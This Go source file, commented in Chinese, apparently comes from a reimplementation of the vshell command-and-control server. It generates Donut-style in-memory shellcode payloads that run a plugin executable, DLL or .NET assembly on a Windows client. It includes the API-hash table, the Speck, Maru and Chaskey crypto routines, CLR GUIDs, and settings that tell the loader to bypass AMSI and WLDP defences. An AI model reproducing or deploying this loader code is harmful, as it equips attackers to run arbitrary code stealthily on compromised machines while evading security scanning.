package runner

// 说明：本文件的 Donut 载荷布局/哈希/加密实现移植自参考项目 xiaoliuhua2/vshell 的
// internal/server/donut.go（MIT License；其 Donut 结构参考 Binject/go-donut，BSD-3-Clause），
// 用于生成原版 RunPlugin 协议要求的 Windows 内存加载插件载荷。

import (
	"crypto/rand"
	"encoding/binary"
	"errors"
	"math/big"
)

// Windows 插件内存加载载荷（RunPlugin 的 Z1）。
//
// 依据：130 原版抓包 + 对输出逐字节分析 + 二进制内 BzezQ2 包（go-donut 的 DonutInstance/
// DonutModule 结构与 API 哈希表，见 github.com/Binject/go-donut，BSD-3-Clause）。
//
// 载荷布局（实例/模块字段偏移与 go-donut 完全一致，已用样本逐字节核对）：
//
//	[13B 前缀] [DonutInstance 0x920B] [DonutModule 0x528B] [原始插件 nB] [0x538B 区域] [loader 代码]
//
//   - 13B 前缀 = 48 83 e4 f0 48 83 c4 08 | e8 | uint32 LE(4992+n)
//     （and rsp,-16; add rsp,8; call rel32 → 跳到 loader 代码入口）
//   - DonutInstance.Len = 4992+n（= 实例+模块+0x538 区域）
//   - DonutInstance.Mod_len = 1328+n
//   - 0x538 区域：非 .net（Entropy=0）全零；.net（Entropy=3）为 1336 字节随机数据（每个请求不同）
//   - loader 代码：amd64 10575B / i386 9576B 固定模板（从原版输出提取）
//
// 两种模式：
//   - .exe/.dll（Entropy=0）：字段明文；KeyMk/KeyCtr/Iv 全零；Hash 用 Iv=0 计算；
//     Module.ModType = 4(exe) / 3(dll)；无 GUID/Sig/Mac。
//   - .net（Entropy=3）：随机 KeyMk/KeyCtr(16+16)、随机 Iv(u64)、随机 Domain(8 小写字母)、
//     随机 Sig(8 小写字母)+Mac=Maru(Sig,Iv)、随机 ModKeyMk/ModKeyCtr、Runtime "v4.0.30319"、
//     Module.ModType = 2(NET_EXE)、复制 6 个 CLR GUID（前 4/2/2 字节交换）、
//     ApiCount 起的全部字段用 Chaskey-CTR(KeyMk,KeyCtr) 加密（含 Module 与原始字节）。

const (
	pluginInstSize   = 0x920
	pluginModSize    = 0x528
	pluginPadSize    = 0x538
	pluginEncOff     = 0x240 // 加密从 ApiCount 开始
	pluginModTypeEXE = 4
	pluginModTypeDLL = 3
	pluginModTypeNET = 2
)

type apiImport struct {
	module string
	name   string
}

// 与 go-donut v0.9.x（Binject/go-donut）api_imports 顺序完全一致（52 项，已用原版 Hash[52] 逐项核对）。
var donutAPIImports = []apiImport{
	{"kernel32.dll", "LoadLibraryA"},
	{"kernel32.dll", "GetProcAddress"},
	{"kernel32.dll", "GetModuleHandleA"},
	{"kernel32.dll", "VirtualAlloc"},
	{"kernel32.dll", "VirtualFree"},
	{"kernel32.dll", "VirtualQuery"},
	{"kernel32.dll", "VirtualProtect"},
	{"kernel32.dll", "Sleep"},
	{"kernel32.dll", "MultiByteToWideChar"},
	{"kernel32.dll", "GetUserDefaultLCID"},
	{"kernel32.dll", "WaitForSingleObject"},
	{"kernel32.dll", "CreateThread"},
	{"kernel32.dll", "GetThreadContext"},
	{"kernel32.dll", "GetCurrentThread"},
	{"kernel32.dll", "GetCommandLineA"},
	{"kernel32.dll", "GetCommandLineW"},
	{"shell32.dll", "CommandLineToArgvW"},
	{"oleaut32.dll", "SafeArrayCreate"},
	{"oleaut32.dll", "SafeArrayCreateVector"},
	{"oleaut32.dll", "SafeArrayPutElement"},
	{"oleaut32.dll", "SafeArrayDestroy"},
	{"oleaut32.dll", "SafeArrayGetLBound"},
	{"oleaut32.dll", "SafeArrayGetUBound"},
	{"oleaut32.dll", "SysAllocString"},
	{"oleaut32.dll", "SysFreeString"},
	{"oleaut32.dll", "LoadTypeLib"},
	{"wininet.dll", "InternetCrackUrlA"},
	{"wininet.dll", "InternetOpenA"},
	{"wininet.dll", "InternetConnectA"},
	{"wininet.dll", "InternetSetOptionA"},
	{"wininet.dll", "InternetReadFile"},
	{"wininet.dll", "InternetCloseHandle"},
	{"wininet.dll", "HttpOpenRequestA"},
	{"wininet.dll", "HttpSendRequestA"},
	{"wininet.dll", "HttpQueryInfoA"},
	{"mscoree.dll", "CorBindToRuntime"},
	{"mscoree.dll", "CLRCreateInstance"},
	{"ole32.dll", "CoInitializeEx"},
	{"ole32.dll", "CoCreateInstance"},
	{"ole32.dll", "CoUninitialize"},
	{"ntdll.dll", "RtlEqualUnicodeString"},
	{"ntdll.dll", "RtlEqualString"},
	{"ntdll.dll", "RtlUnicodeStringToAnsiString"},
	{"ntdll.dll", "RtlInitUnicodeString"},
	{"ntdll.dll", "RtlExitUserThread"},
	{"ntdll.dll", "RtlExitUserProcess"},
	{"ntdll.dll", "RtlCreateUnicodeString"},
	{"ntdll.dll", "RtlGetCompressionWorkSpaceSize"},
	{"ntdll.dll", "RtlDecompressBuffer"},
	{"ntdll.dll", "NtContinue"},
	{"kernel32.dll", "AddVectoredExceptionHandler"},
	{"kernel32.dll", "RemoveVectoredExceptionHandler"},
}

// CLR 相关 GUID（go-donut types.go 原始字节序；写入时按 swapUUID 交换前 4/2/2 字节）。
var (
	guidCLSIDCLRMetaHost    = [16]byte{0x92, 0x80, 0x18, 0x8d, 0x0e, 0x8e, 0x48, 0x67, 0xb3, 0x0c, 0x7f, 0xa8, 0x38, 0x84, 0xe8, 0xde}
	guidIIDICLRMetaHost     = [16]byte{0xd3, 0x32, 0xdb, 0x9e, 0xb9, 0xb3, 0x41, 0x25, 0x82, 0x07, 0xa1, 0x48, 0x84, 0xf5, 0x32, 0x16}
	guidIIDICLRRuntimeInfo  = [16]byte{0xbd, 0x39, 0xd1, 0xd2, 0xba, 0x2f, 0x48, 0x6a, 0x89, 0xb0, 0xb4, 0xb0, 0xcb, 0x46, 0x68, 0x91}
	guidCLSIDCorRuntimeHost = [16]byte{0xcb, 0x2f, 0x67, 0x23, 0xab, 0x3a, 0x11, 0xd2, 0x9c, 0x40, 0x00, 0xc0, 0x4f, 0xa3, 0x0a, 0x3e}
	guidIIDICorRuntimeHost  = [16]byte{0xcb, 0x2f, 0x67, 0x22, 0xab, 0x3a, 0x11, 0xd2, 0x9c, 0x40, 0x00, 0xc0, 0x4f, 0xa3, 0x0a, 0x3e}
	guidIIDAppDomain        = [16]byte{0x05, 0xf6, 0x96, 0xdc, 0x2b, 0x29, 0x36, 0x63, 0xad, 0x8b, 0xc4, 0x38, 0x9c, 0xf2, 0xa7, 0x13}
)

func swapGUIDBytes(g [16]byte) [16]byte {
	var o [16]byte
	o[0], o[1], o[2], o[3] = g[3], g[2], g[1], g[0]
	o[4], o[5] = g[5], g[4]
	o[6], o[7] = g[7], g[6]
	copy(o[8:], g[8:])
	return o
}

func rotr32(v, n uint32) uint32 { return (v >> n) | (v << (32 - n)) }

// speck 64/128：go-donut donut_crypt.go 移植。
func speck(mk []byte, p uint64) uint64 {
	w0 := uint32(p)
	w1 := uint32(p >> 32)
	var k [4]uint32
	for i := 0; i < 4; i++ {
		k[i] = binary.LittleEndian.Uint32(mk[i*4 : i*4+4])
	}
	for i := uint32(0); i < 27; i++ {
		w0 = (rotr32(w0, 8) + w1) ^ k[0]
		w1 = rotr32(w1, 29) ^ w0
		t := k[3]
		k[3] = (rotr32(k[1], 8) + k[0]) ^ i
		k[0] = rotr32(k[0], 29) ^ k[3]
		k[1] = k[2]
		k[2] = t
	}
	return uint64(w1)<<32 | uint64(w0)
}

// maru：go-donut Maru 哈希（输入按 C 字符串语义，遇 0 或满 64 字节截断）。
func maru(input []byte, iv uint64) uint64 {
	h := iv
	var b [16]byte
	idx, length := 0, 0
	for {
		ended := false
		if length == len(input) || length == 64 || (length < len(input) && input[length] == 0) {
			for j := idx; j < 16; j++ {
				b[j] = 0
			}
			b[idx] = 0x80
			if idx >= 12 {
				h ^= speck(b[:], h)
				b = [16]byte{}
			}
			binary.LittleEndian.PutUint32(b[12:], uint32(length)*8)
			idx = 16
			ended = true
		} else {
			b[idx] = input[length]
			idx++
			length++
		}
		if idx == 16 {
			h ^= speck(b[:], h)
			idx = 0
			if ended {
				return h
			}
		}
	}
}

func chaskey(mk, block []byte) [16]byte {
	var p [4]uint32
	var k [4]uint32
	for i := 0; i < 4; i++ {
		p[i] = binary.LittleEndian.Uint32(block[i*4 : i*4+4])
		k[i] = binary.LittleEndian.Uint32(mk[i*4 : i*4+4])
		p[i] ^= k[i]
	}
	for i := 0; i < 16; i++ {
		p[0] += p[1]
		p[1] = rotr32(p[1], 27) ^ p[0]
		p[2] += p[3]
		p[3] = rotr32(p[3], 24) ^ p[2]
		p[2] += p[1]
		p[0] = rotr32(p[0], 16) + p[3]
		p[3] = rotr32(p[3], 19) ^ p[0]
		p[1] = rotr32(p[1], 25) ^ p[2]
		p[2] = rotr32(p[2], 16)
	}
	var out [16]byte
	for i := 0; i < 4; i++ {
		p[i] ^= k[i]
		binary.LittleEndian.PutUint32(out[i*4:], p[i])
	}
	return out
}

// donutEncrypt：Chaskey-CTR（异或流，加解密同一函数），会原地递增 ctr（与原版一致）。
func donutEncrypt(mk, ctr, data []byte) []byte {
	out := make([]byte, len(data))
	c := make([]byte, 16)
	copy(c, ctr)
	for off := 0; off < len(data); off += 16 {
		x := chaskey(mk, c)
		n := len(data) - off
		if n > 16 {
			n = 16
		}
		for i := 0; i < n; i++ {
			out[off+i] = data[off+i] ^ x[i]
		}
		for i := 15; i >= 0; i-- {
			c[i]++
			if c[i] != 0 {
				break
			}
		}
	}
	return out
}

var pluginRandBytes = randomBytes
var pluginRandLetters = randomLowerLetters

func randomLowerLetters(n int) []byte {
	const alpha = "abcdefghijklmnopqrstuvwxyz"
	out := make([]byte, n)
	max := big.NewInt(int64(len(alpha)))
	for i := range out {
		v, err := rand.Int(rand.Reader, max)
		if err != nil {
			out[i] = alpha[i%len(alpha)]
			continue
		}
		out[i] = alpha[v.Int64()]
	}
	return out
}

func randomBytes(n int) []byte {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return b
}

// pluginKind 由插件扩展名决定：exe / dll / net。
func pluginKind(name string) string {
	switch {
	case hasSuffixFold(name, ".net"):
		return "net"
	case hasSuffixFold(name, ".dll"):
		return "dll"
	default:
		return "exe"
	}
}

func hasSuffixFold(s, suf string) bool {
	if len(s) < len(suf) {
		return false
	}
	tail := s[len(s)-len(suf):]
	for i := 0; i < len(suf); i++ {
		a, b := tail[i], suf[i]
		if a >= 'A' && a <= 'Z' {
			a += 'a' - 'A'
		}
		if b >= 'A' && b <= 'Z' {
			b += 'a' - 'A'
		}
		if a != b {
			return false
		}
	}
	return true
}

// buildPluginPayload 生成 Windows 客户端插件运行载荷（Z1 原始字节，调用方再做 hex 编码）。
// arch: "amd64" 或 "i386"（由客户端 OsName 决定）。
func buildPluginPayload(kind, arch string, data []byte) ([]byte, error) {
	var loader []byte
	switch arch {
	case "amd64":
		loader = pluginLoaderAMD64
	case "i386":
		loader = pluginLoader386
	default:
		return nil, errors.New("unsupported arch")
	}
	n := len(data)
	inst := make([]byte, pluginInstSize)
	mod := make([]byte, pluginModSize)

	binary.LittleEndian.PutUint32(inst[0:], uint32(4992+n))
	binary.LittleEndian.PutUint32(inst[0x230:], 0) // ExitOpt（.net=0；exe/dll 在下方设为 1）
	binary.LittleEndian.PutUint32(inst[0x240:], uint32(len(donutAPIImports)))
	copy(inst[0x244:], "ole32;oleaut32;wininet;mscoree;shell32")
	copy(inst[0x358:], "amsi")
	copy(inst[0x360:], "clr")
	copy(inst[0x364:], "wldp")
	binary.LittleEndian.PutUint32(inst[0x56c:], 3) // Bypass=3
	copy(inst[0x570:], "WldpQueryDynamicCodeTrust")
	copy(inst[0x590:], "WldpIsClassInApprovedList")
	copy(inst[0x5b0:], "AmsiInitialize")
	copy(inst[0x5c0:], "AmsiScanBuffer")
	copy(inst[0x5d0:], "AmsiScanString")
	binary.LittleEndian.PutUint32(inst[0x6e4:], 1) // Type=PIC
	binary.LittleEndian.PutUint64(inst[0x918:], uint64(1328+n))

	binary.LittleEndian.PutUint32(mod[0:], pluginModTypeEXE)
	binary.LittleEndian.PutUint32(mod[8:], 1) // Compress=1
	binary.LittleEndian.PutUint32(mod[0x524:], uint32(n))

	isNet := kind == "net"
	var pad []byte
	if isNet {
		// Entropy=3：随机密钥 / Iv / Domain / Sig / ModKey；Hash 用随机 Iv 计算
		km := pluginRandBytes(16)
		kc := pluginRandBytes(16)
		copy(inst[4:], km)
		copy(inst[0x14:], kc)
		ivb := pluginRandBytes(8)
		iv := binary.LittleEndian.Uint64(ivb)
		binary.LittleEndian.PutUint64(inst[0x28:], iv)
		for i, ai := range donutAPIImports {
			h := maru([]byte(ai.module), iv) ^ maru([]byte(ai.name), iv)
			binary.LittleEndian.PutUint64(inst[0x30+i*8:], h)
		}
		binary.LittleEndian.PutUint32(inst[0x234:], 3) // Entropy=3
		for off, g := range map[int][16]byte{
			0x614: guidCLSIDCLRMetaHost,
			0x624: guidIIDICLRMetaHost,
			0x634: guidIIDICLRRuntimeInfo,
			0x644: guidCLSIDCorRuntimeHost,
			0x654: guidIIDICorRuntimeHost,
			0x664: guidIIDAppDomain,
		} {
			sg := swapGUIDBytes(g)
			copy(inst[off:], sg[:])
		}
		sig := pluginRandLetters(8)
		copy(inst[0x7f0:], sig)
		binary.LittleEndian.PutUint64(inst[0x8f0:], maru(sig, iv)) // Mac
		mmk := pluginRandBytes(16)
		mctr := pluginRandBytes(16)
		copy(inst[0x8f8:], mmk)
		copy(inst[0x908:], mctr)
		// Module：.net = NET_EXE(2)，Runtime 固定，Domain 随机 8 小写字母
		binary.LittleEndian.PutUint32(mod[0:], pluginModTypeNET)
		copy(mod[0x0c:], "v4.0.30319")
		copy(mod[0x10c:], pluginRandLetters(8))
		pad = pluginRandBytes(pluginPadSize)
		_ = mmk
		_ = mctr
		// 组装明文（instance[0x240:] + module + data）后整体加密
		plain := make([]byte, 0, pluginInstSize-pluginEncOff+pluginModSize+n)
		plain = append(plain, inst[pluginEncOff:]...)
		plain = append(plain, mod...)
		plain = append(plain, data...)
		enc := donutEncrypt(km, kc, plain)
		copy(inst[pluginEncOff:], enc[:pluginInstSize-pluginEncOff])
		rest := enc[pluginInstSize-pluginEncOff:]
		out := make([]byte, 0, 13+pluginInstSize+pluginModSize+n+pluginPadSize+len(loader))
		prefix := pluginPrefix(n)
		out = append(out, prefix...)
		out = append(out, inst...)
		out = append(out, rest...)
		out = append(out, pad...)
		out = append(out, loader...)
		return out, nil
	}

	// .exe/.dll（Entropy=0）：明文；Iv=0；Hash 用 Iv=0；ExitOpt=1
	binary.LittleEndian.PutUint32(inst[0x230:], 1)
	binary.LittleEndian.PutUint32(mod[0:], pluginModTypeEXE)
	if kind == "dll" {
		binary.LittleEndian.PutUint32(mod[0:], pluginModTypeDLL)
	}
	for i, ai := range donutAPIImports {
		h := maru([]byte(ai.module), 0) ^ maru([]byte(ai.name), 0)
		binary.LittleEndian.PutUint64(inst[0x30+i*8:], h)
	}
	pad = make([]byte, pluginPadSize)
	out := make([]byte, 0, 13+pluginInstSize+pluginModSize+n+pluginPadSize+len(loader))
	out = append(out, pluginPrefix(n)...)
	out = append(out, inst...)
	out = append(out, mod...)
	out = append(out, data...)
	out = append(out, pad...)
	out = append(out, loader...)
	return out, nil
}

func pluginPrefix(n int) []byte {
	p := make([]byte, 13)
	copy(p, []byte{0x48, 0x83, 0xe4, 0xf0, 0x48, 0x83, 0xc4, 0x08, 0xe8})
	binary.LittleEndian.PutUint32(p[9:], uint32(4992+n))
	return p
}
